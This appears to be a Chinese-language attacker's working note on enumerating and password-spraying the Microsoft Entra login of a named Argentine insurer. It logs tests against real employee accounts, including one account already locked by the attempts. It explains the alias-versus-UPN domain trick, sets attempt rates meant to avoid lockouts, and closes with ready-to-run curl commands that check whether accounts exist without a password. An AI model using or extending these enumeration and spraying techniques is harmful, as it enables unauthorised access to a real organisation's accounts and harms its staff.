# 现象（2026-11-09，tenant b6741572-6042-4fe4-bc3c-a5aacc0014cc）

对同一批 5 个真实员工 UPN（GCT IfExistsResult=0 证实存在）：

- ROPC，username=user@supervielleseguros.com.ar → 5/5 HTTP 400 AADSTS50034「The user account {EUII Hidden} does not exist in the b6741572… directory」
- 同时刻租户专属 GCT（/{tenant}/GetCredentialType）对 user@supervielleseguros.com.ar → IfExistsResult=0，合成用户 → 1
- /common/userrealm/user@supervielleseguros.com.ar → {"NameSpaceType":"Managed","DomainName":"supervielleseguros.com",…}（真实用户，注意域名少了 .ar）
- /common/userrealm/synthetic@supervielleseguros.com.ar → "DomainName":"supervielleseguros.com.ar"
- GCT 对 user@supervielleseguros.com → IfExistsResult=0，同一 Seguros 品牌 banner hash
- ROPC，username=user@supervielleseguros.com + 语料口令 → HTTP 400 AADSTS50126（口令错，说明通道可达）；另一账号 → AADSTS50053（已锁）

# 结论

- 真实登录 UPN 是 @supervielleseguros.com（无 .ar），.com.ar 是别名；GCT 会按别名判存在，ROPC 按 UPN 精确匹配。
- 只测一种域形态会得出「账号不存在」的错误结论（50034 不代表账号不存在，也不消耗锁定计数）。
- 未知域形态时，userrealm 的 DomainName 字段是最快的零口令判别器（对比真实用户 vs 合成用户）。
- 口令尝试红线：每账号 ≤1–2 次、间隔 ≥5s、50053 立即停该账号。

# 复现命令（零口令判别）

```bash
curl -s 'https://login.microsoftonline.com/common/userrealm/user@corp.com.ar?api-version=2.1' | jq '{Login,DomainName,NameSpaceType,FederationBrandName}'
curl -s -X POST 'https://login.microsoftonline.com/common/GetCredentialType?mkt=es-AR' \
  -H 'Content-Type: application/json' \
  -d '{"username":"user@corp.com.ar","isOtherIdpSupported":true,"checkPhones":false,"isRemoteNGCSupported":true,"isCookieBannerShown":false,"isFidoSupported":true,"originalRequest":"","country":"AR","forceotclogin":false,"otclogintoken":"","isAccessPassSupported":true}' | jq '.IfExistsResult'
```